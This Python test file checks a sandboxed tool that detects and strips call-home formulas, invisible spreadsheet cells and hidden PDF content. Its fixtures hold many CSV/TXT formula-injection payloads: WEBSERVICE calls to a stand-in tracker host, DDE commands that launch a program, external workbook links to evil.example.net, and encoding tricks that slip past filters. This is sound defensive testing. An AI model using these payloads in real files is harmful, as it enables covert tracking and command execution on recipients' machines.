"""What a spreadsheet program computes in a plain text table, the cells a workbook does not show, and the parts of a
PDF that no page shows. Runs in the sandbox image:

  docker run --rm --network none --memory 2g -v "$PWD:/repo" -w /repo --entrypoint /opt/unburnt/bin/python3 \
    unburnt-sandbox:dev tests/test_tables.py
"""
import io
import json
import subprocess
import sys
import tempfile
from pathlib import Path

import openpyxl
import pymupdf
from openpyxl.styles import Font, PatternFill

ROOT = Path(__file__).resolve().parent.parent
sys.path.insert(0, str(ROOT / "sandbox"))
from unburnt import clean, inspect_file, tables  # noqa: E402

T = Path(tempfile.mkdtemp())
(T / "clean").mkdir()
fails = 0


def check(what, ok, got=""):
    global fails
    fails += not ok
    print("ok  " if ok else "FAIL", what, "" if ok else ascii(got)[:900], flush=True)


def look(name, data):
    (T / name).write_bytes(data if isinstance(data, bytes) else data.encode("utf-8"))
    return inspect_file.inspect(T / name)


def calls(r):
    return [f for f in r.findings if f.kind == "call_home" and f.severity == "high"]


def stripped(name):
    return Path(clean.strip(T / name, T / "clean")["output"])


def refused(name):
    """Why this file does not keep its own format, or nothing."""
    try:
        stripped(name)
    except RuntimeError as e:
        return str(e)
    return ""


# ---------- formulas in text: each of these made Excel 16 fetch an address, from the file or from an earlier copy of it
W = 'WEBSERVICE("http://"&"tracker."&"example.net/x")'
SPLIT = "=" + W
q = lambda f: '"' + f.replace('"', '""') + '"'  # noqa: E731
H, TAB = "Name,Hours\nPump crew,212\n", "Name\tHours\nTotal\t"
CALLS = (
    ("in quotes, its address in three parts", "csv", f"{H}Total,{q(SPLIT)}\n"), ("that starts a program", "csv", "Name,Hours\nTotal,=cmd|'/c calc'!A1\n"),
    ("that starts a program behind a plus", "csv", "Name\n+cmd|'/c calc'!A1\n"), ("that starts one after a number, in a .txt", "txt", TAB + "-1+cmd|'/c calc'!A1\n"),
    ("behind an @", "csv", f"Name\n{q('@' + W)}\n"), ("behind a minus", "csv", f"Name\n{q('-' + W)}\n"), ("with a space after the sign", "csv", f"{H}T,{q('= ' + W)}\n"),
    ("with semicolons between the cells", "csv", f"Name;Hours\nTotal;{SPLIT}\n"), ("with tabs between the cells", "tsv", f"{TAB}{SPLIT}\n"),
    ("in a UTF-16 .csv", "csv", f"{TAB}{SPLIT}\n".encode("utf-16")), ("with old Mac line ends", "csv", f"Name,Hours\rTotal,{q(SPLIT)}\r"),
    ("that reads another workbook on a web page", "csv", "Name\n='http://evil.example.net/x/[a.xlsx]S'!A1\n"), ("that reads one on a server", "csv", "Name\n='\\\\evil.example.net\\x\\[a.xlsx]S'!A1\n"),
    ("behind an empty string", "csv", f"Name\n{q('=' + chr(34) * 2 + '&' + W)}\n"), ("in full-width letters' sign", "csv", f"Name\n{q(chr(0xff1d) + W)}\n"),
    ("in a table that starts like a web page", "csv", f"<html>,b\nTotal,{q(SPLIT)}\n"),
    # what the second attack found
    ("with a line break after the sign", "csv", f"{H}T,{q('=' + chr(10) + W)}\n"), ("with 300 line breaks in it", "csv", f"{H}T,{q('=1' + chr(10) * 300 + '&' + W)}\n"),
    ("behind a word and a line break", "csv", H + "T," + q('="x"\n&' + W) + "\n"), ("behind a plus and a line break", "csv", f"{H}T,{q('+' + chr(10) + W)}\n"),
    ("behind a plus, a number and a line break", "csv", f"{H}T,{q('+1' + chr(10) + '&' + W)}\n"), ("behind a comma in quotes", "csv", H + "T," + q('+","&' + W) + "\n"),
    ("behind a number with a comma, for an Excel that counts that way", "csv", f"Nom;Heures\nTotal;-1,5&{W}\n"),
    ("behind a semicolon in quotes", "csv", H + "T," + q('+";"&' + W) + "\n"), ("behind a list of numbers", "csv", H + "T," + q("-{1,2}&" + W) + "\n"),
    ("outside the quotes that hold its sign", "csv", f'{H}T,"="{W}\n'), ("behind two quotes", "csv", f'{H}T,""{SPLIT}\n'),
    ("inside another function", "csv", f"{H}T,{q('=IFERROR(' + W + ',0)')}\n"), ("with zero bytes between the letters", "csv", f"Na\0me,Hours\nTotal,\0=\0{W}\n"),
    ("behind a zero byte that looks like UTF-16", "csv", f"<\0Name,Hours\nTotal,{SPLIT}\n"), ("in UTF-16 with no mark", "csv", f"Name,Hours\r\nTotal,{SPLIT}\r\n".encode("utf-16-le")),
    ("in UTF-16 that breaks off", "csv", f"{TAB}{SPLIT}\n".encode("utf-16") + b"x"), ("in UTF-32", "csv", f"{TAB}{SPLIT}\n".encode("utf-32")),
    ("in a .txt", "txt", f"{TAB}{SPLIT}\n"), ("the way Excel saves Unicode text", "txt", f"{TAB}{SPLIT}\n".encode("utf-16")), ("in a .txt behind a number", "txt", f"{TAB}=1*{W}\n"),
    ("in a .txt behind a minus", "txt", f"{TAB}-{W}\n"), ("in a .txt in brackets", "txt", f"{TAB}=({W})\n"), ("in a .txt behind another cell", "txt", f"{TAB}=A1&{W}\n"),
    ("in a .txt behind an empty string", "txt", TAB + '=""&' + W + "\n"), ("in a .txt with a line break", "txt", f"{TAB}{q('=' + chr(10) + W)}\n"), ("in a .text", "text", f"{TAB}=1*{W}\n"),
    ("behind a separator of its own", "csv", f"sep=~\nName~Hours\nTotal~{SPLIT}\n"), ("behind one with a space in front", "csv", f" sep=~\nName~Hours\nTotal~{SPLIT}\n"),
    ("behind one with a space in it", "csv", f"sep =~\nName~Hours\nTotal~{SPLIT}\n"), ("behind one with a letter that nobody sees", "csv", f"s\u200bep=~\nName~Hours\nTotal~{SPLIT}\n"),
    ("behind one with a zero byte", "csv", f"sep=\0~\nName~Hours\nTotal~{SPLIT}\n"), ("in Excel's old text format", "csv", f"ID;PWXL;N;E\r\nC;Y1;X1;K0;E{W}\r\nE\r\n"),
    ("in the same under .txt", "txt", f"ID;P\r\nC;Y1;X1;K0;E{W}\r\nE\r\n"))
for n, (what, end, body) in enumerate(CALLS):
    r = look(f"t{n}.{end}", body)
    check(f"a formula {what} is a tracker", len([f for f in calls(r) if "formula that fetches" in f.detail]) == 1, r.findings)
    why = refused(f"t{n}.{end}")
    check("   and that file does not stay a table", "formula" in why or "separator" in why or "old text" in why, why)
    text = clean.marks.without(tables.read((T / f"t{n}.{end}").read_bytes()))[0]
    left = tables.as_words(text, end in ("csv", "tsv"))[0]
    if not tables.more_than_a_table(text):
        check("   nor would one be left in it if it did", not tables.formulas(left, True) and left.count("'") > text.count("'"), left)
check("a separator in letters of another alphabet does not get by", "separator" in (look("dze.csv", f"\u0455ep=~\nName~Hours\nTotal~{SPLIT}\n") and refused("dze.csv")), refused("dze.csv"))
for f in ("=1+1", "=A1", "-SUM(A1)", '="a"&"b"', "+A1*Rate(2)"):
    look("harmless.csv", f"{H}Total,{q(f)}\nNext;{f};x\n")
    left = tables.read(stripped("harmless.csv").read_bytes())
    check(f"{f} is words in the copy", not tables.formulas(left, True) and left.count("'" + f[0]) == 2, left)
table = 'Item,Q3,Q4,Phone,Code\nPump,-5,+3.2%,+1 613 555 0100,="007"\n"Valve, brass","-1,234.50",-,- to check,"=""0042"""\nHose,-5 (est),@dana,a = b,2026-12-14\n'
r = look("plain.csv", table)
check("numbers, phones, dashes, handles and codes in quotes are not formulas", not r.findings and stripped("plain.csv").read_text(encoding="utf-8") == table, (r.findings, tables.formulas(table, True)))
for name, body in (("pipe.csv", "Item|Delta|Note\nPump|-12|down\n-4|x|y(z)\n"), ("phones.txt", "+16135550100|Dana\n+1 613 555 0101 cell (new)\n"), ("row.csv", "-5,Pump (small),x\n-1.5,-2,check(x)\n"),
                   ("quoted.csv", '"-1,234.50","Pump(small)"\n"- old, brass","see file(s)"\n'), ("notes.csv", "Item,Note\nPump,- check (twice)\nDana,@dana (Globe)\nLee,- call (Dana) back\nLee,- image (see above)\n"),
                   ("empty.csv", "Item,Q1,Kind\nPump,-,Valve(x)\nHose,=,x\n====,+,x\n"), ("months.csv", "Jan,Feb\n-5,-6\n-7;-8\n"), ("ids.csv", "ID;Name\n1;Dana\n"), ("id.csv", "ID,Name\n1,Dana\n")):
    r = look(name, body)
    check(f"{name}: an ordinary table has no formula and stays as it is", not r.findings and stripped(name).read_text(encoding="utf-8") == body, (r.findings, refused(name) or stripped(name).read_text(encoding="utf-8")))
r = look("sum.csv", "Item,Paid\nPump,12\nTotal,=SUM(B2:B2)\n")
check("a sum is mentioned and is no tracker", [(f.kind, f.severity) for f in r.findings] == [("note", "low")], r.findings)
check("   and the copy has it as words", stripped("sum.csv").read_text(encoding="utf-8") == "Item,Paid\nPump,12\nTotal,'=SUM(B2:B2)\n")
letter = "Dear all,\n\n- the pumps (see the list)\n- the valves\n=====\n+ one more thing (urgent)\nWe agreed = nothing.\n"
r = look("letter.txt", letter)
check("a list in a letter is not a table", not r.findings and stripped("letter.txt").read_text(encoding="utf-8") == letter, r.findings)
look("old.csv", "Nom,Heures\nHélène,=SUM(1)\n".encode("cp1252"))
check("the letters of an older Windows program survive", "Hélène,'=SUM(1)" in stripped("old.csv").read_text(encoding="utf-8-sig"), stripped("old.csv").read_bytes())
for name in ("page.md", "run.bat"):
    if not (T / name).exists():
        (T / name).write_text("![x](http://tracker.example.net/p.png)\n" if name == "page.md" else "@echo off\nstart calc\n")
    try:
        got = stripped(name).name
    except RuntimeError as e:
        got = e
    check(f"{name} does not keep its own format", isinstance(got, RuntimeError), got)
    check("   and leaves no copy behind", not list((T / "clean").glob(f"{Path(name).stem}*")), list((T / "clean").iterdir()))
for name, body in (("link.url", "[InternetShortcut]\r\nURL=http://tracker.example.net/x\r\n"), ("q.iqy", "WEB\r\n1\r\nhttp://tracker.example.net/x\r\n"), ("s.slk", f"ID;PWXL;N;E\r\nC;Y1;X1;K0;E{SPLIT[1:]}\r\nE\r\n")):
    check(f"{name}: opening it calls out, and the note says so", len(calls(look(name, body))) == 1, look(name, body).findings)

# ---------- the whole way: scan, copy, check, note
box = T / "desk" / "inbox"
box.mkdir(parents=True)
(box / "overtime.csv").write_text(f"Name,Hours\nPump crew,212\nTotal,{q(SPLIT)}\n")


def tool(*args):
    d = subprocess.run([sys.executable, "-m", "unburnt", *args], capture_output=True, text=True, cwd=ROOT / "sandbox", timeout=300)
    return d.stdout + d.stderr


said = tool("scan", str(box)) + tool("clean", "--mode", "strip", "--out", str(T / "desk" / "clean"), str(box / "overtime.csv")) + tool("notes", str(box))
note = (T / "desk" / "notes" / "overtime.csv.md").read_text(encoding="utf-8")
check("the note on such a table says it would have called home", "WEBSERVICE" in note.split("Would call home:")[1].split("Could identify")[0], (note, said[-900:]))
made = sorted(f.name for f in (T / "desk" / "clean").iterdir())
check("and its copy is a picture of the table that passes the check", "0 high findings remain" in said and "does not stay a table" in said and made == ["overtime.unburnt.pdf"], (made, said[-900:]))


# ---------- cells nobody sees
def book(change):
    wb, f = openpyxl.Workbook(), io.BytesIO()
    ws = wb.active
    for row in (["Item", "Cost"], ["Pump", 1200], ["Valve", 0], ["Exported by jwhitcombe", 77]):
        ws.append(row)
    change(ws)
    wb.save(f)
    return f.getvalue()


def all_of(ws, **what):
    for c in ws[4]:
        for k, v in what.items():
            setattr(c, k, v)


def shown(name):
    ws = openpyxl.load_workbook(stripped(name)).active
    return [c for row in ws.iter_rows(values_only=True) for c in row if c is not None]


for what, how in (("white on white", dict(font=Font(color="FFFFFFFF"))), ("in the theme's white", dict(font=Font(color=openpyxl.styles.colors.Color(theme=0)))),
                  ("almost white", dict(font=Font(color="FFFEFEFE"))), ("in a format that shows nothing", dict(number_format=";;;"))):
    r = look("cells.xlsx", book(lambda ws: all_of(ws, **how)))
    check(f"cells {what} are found", [f.excerpt for f in r.findings if f.detail.startswith("cells that nobody sees")] == ["Exported by jwhitcombe; 77"], r.findings)
    check("   and are not in the copy", shown("cells.xlsx") == ["Item", "Cost", "Pump", 1200, "Valve", 0], shown("cells.xlsx"))
r = look("bar.xlsx", book(lambda ws: all_of(ws, font=Font(color="FFFFFFFF"), fill=PatternFill("solid", fgColor="FF203040"))))
check("white words on a dark bar are ordinary, and stay", not any("nobody sees" in f.detail for f in r.findings) and "Exported by jwhitcombe" in shown("bar.xlsx"), r.findings)
r = look("nought.xlsx", book(lambda ws: [setattr(c, "number_format", "0;;;@") for row in ws for c in row]))
check("a format that leaves out noughts hides no words", not any("nobody sees" in f.detail for f in r.findings) and "Exported by jwhitcombe" in shown("nought.xlsx"), (r.findings, shown("nought.xlsx")))


# ---------- parts of a PDF that no page shows
def paper(change):
    d = pymupdf.open()
    page = d.new_page()
    page.insert_text((72, 72), "The board met on Tuesday.")
    change(d, page)
    return d.tobytes()


def layer(on):
    def put(d, page):
        page.insert_text((72, 200), "Printed for Dana Whitfield", oc=d.add_ocg("Recipient", on=on))
    return put


def crop(d, page, turn=0):
    page.insert_text((300, 780), "Printed for Dana Whitfield")
    page.set_cropbox(pymupdf.Rect(40, 40, 500, 700))
    page.set_rotation(turn)


hidden = lambda r, w: [f.excerpt for f in r.findings if f.kind == "hidden_content" and w in f.detail]  # noqa: E731
r = look("off.pdf", paper(layer(False)))
check("a layer that is switched off is found", hidden(r, "switched off") == ["Recipient"], r.findings)
check("a layer that is on is ordinary", not hidden(look("on.pdf", paper(layer(True))), "switched off"))
for turn in (0, 90):
    r = look("crop.pdf", paper(lambda d, page: crop(d, page, turn)))
    check(f"words outside a cropped page are found, page turned by {turn}", hidden(r, "outside the part") == ["Printed for Dana Whitfield"], r.findings)
def boxes(media, crop=None, unit=None, words="Printed for Dana Whitfield"):
    def put(d, page):
        page.insert_text((300, 780), words)
        d.xref_set_key(page.xref, "MediaBox", media)
        for k, v in (("CropBox", crop), ("UserUnit", unit)):
            if v:
                d.xref_set_key(page.xref, k, v)
    return put


for what, args, want in (("a crop larger than the page", ("[0 0 595 842]", "[-20 -20 700 900]"), []), ("one that hangs over its edge", ("[0 0 595 842]", "[-20 100 700 900]"), ["Printed for Dana Whitfield"]),
                         ("a page that starts below nought", ("[-30 -30 595 842]", "[0 100 595 842]"), ["Printed for Dana Whitfield"]), ("the same, showing it all", ("[-30 -30 595 842]", "[0 0 595 842]"), []),
                         ("a crop beside the page", ("[0 0 595 842]", "[1000 1000 1200 1200]"), []), ("a page in units of its own", ("[0 0 595 842]", "[0 100 595 842]", "2"), ["Printed for Dana Whitfield"]),
                         ("a hair's difference", ("[0 0 595.276 841.89]", "[0 0 595.2756 841.8898]"), [])):
    r = look("box.pdf", paper(boxes(*args)))
    check(f"{what}: read, and only words that are not shown are named", not r.errors and hidden(r, "outside the part") == want, (r.errors, r.findings))
r = look("fits.pdf", paper(lambda d, page: page.set_cropbox(pymupdf.Rect(40, 40, 500, 700))))
check("a crop that leaves out no words is ordinary", not hidden(r, "outside the part"), r.findings)
print(f"failures: {fails}")
sys.exit(bool(fails))
